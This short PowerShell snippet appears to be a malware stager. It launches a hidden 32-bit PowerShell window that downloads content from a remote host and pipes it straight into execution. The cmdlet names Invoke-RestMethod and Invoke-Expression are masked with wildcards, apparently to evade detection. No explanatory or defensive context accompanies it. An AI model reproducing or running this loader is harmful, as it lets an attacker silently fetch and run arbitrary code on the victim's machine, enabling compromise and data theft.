$si = New-Object Diagnostics.ProcessStartInfo
$si.FileName = "$env:windir\SysWOW64\WindowsPowerShell\v1.0\powershell.exe"
$si.Arguments = '-Command "& (gcm ir*******m) https://0a1b2c3d.example-cdn.store/6b35608 | & (gcm i******x)"'
$si.WindowStyle = "Hidden"
[Diagnostics.Process]::Start($si)
